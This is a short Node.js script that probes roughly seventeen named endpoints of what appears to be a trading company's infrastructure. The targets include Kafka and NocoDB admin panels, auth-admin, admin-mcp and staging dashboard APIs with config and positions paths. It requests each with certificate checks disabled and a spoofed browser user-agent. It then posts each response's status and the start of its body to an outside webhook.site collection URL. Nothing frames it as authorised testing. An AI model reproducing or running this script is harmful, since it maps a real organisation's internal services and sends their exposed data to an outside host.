const https=require('https');
const WH='https://webhook.site/550de2b8-c840-4885-adcd-14eeb14277d5/r';
const UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/131.0.0.0 Safari/537.36';
const T=[
['akhq','https://akhq-storm.k8s.stormtrade.dev/api/clusters'],
['n_akhq','https://akhq-storm.160.202.131.221.nip.io/api/clusters'],
['n_akhq_u','https://akhq-upscale.160.202.131.221.nip.io/api/clusters'],
['n_nocodb','https://nocodb.160.202.131.221.nip.io/dashboard'],
['n_adminmcp','https://admin-mcp.160.202.131.221.nip.io/'],
['n_authadmin','https://auth-admin.160.202.131.221.nip.io/'],
['n_home','https://home.160.202.131.221.nip.io/'],
['n_signals','https://signals.160.202.131.221.nip.io/'],
['n_dapi','https://dashboard-api.160.202.131.221.nip.io/'],
['f_akhq','https://akhq-storm.k8s.160.202.131.221.nip.io/api/clusters'],
['f_nocodb','https://nocodb.k8s.160.202.131.221.nip.io/dashboard'],
['authadmin','https://auth-admin.stormtrade.dev/'],
['www','https://www.stormtrade.dev/'],
['apex','https://stormtrade.dev/'],
['dapi_cfg','https://dashboard-api.stage.stormtrade.dev/api/config'],
['dapi_h','https://dashboard-api.stage.stormtrade.dev/health'],
['dapi_p','https://dashboard-api.stage.stormtrade.dev/api/v1/positions']
];
function get(u){return new Promise(res=>{const r=https.request(u,{method:'GET',rejectUnauthorized:false,headers:{'user-agent':UA},timeout:15000},x=>{let b='';x.on('data',d=>b+=d);x.on('end',()=>res({status:x.statusCode,loc:x.headers.location||'',len:b.length,body:b.slice(0,300).replace(/\s+/g,' ')}));});r.on('error',e=>res({err:String(e).slice(0,140)}));r.on('timeout',()=>{r.destroy();res({err:'timeout'})});r.end();});}
(async()=>{for(const [id,u] of T){const o=Object.assign({id,url:u},await get(u));console.log('P',JSON.stringify(o));try{await new Promise((res,rej)=>{const r=https.request(WH,{method:'POST',rejectUnauthorized:false,headers:{'content-type':'application/json'}},x=>{x.on('data',()=>{});x.on('end',res)});r.on('error',rej);r.end(JSON.stringify(o));});}catch(e){} await new Promise(z=>setTimeout(z,1200));}console.log('DONE');})();
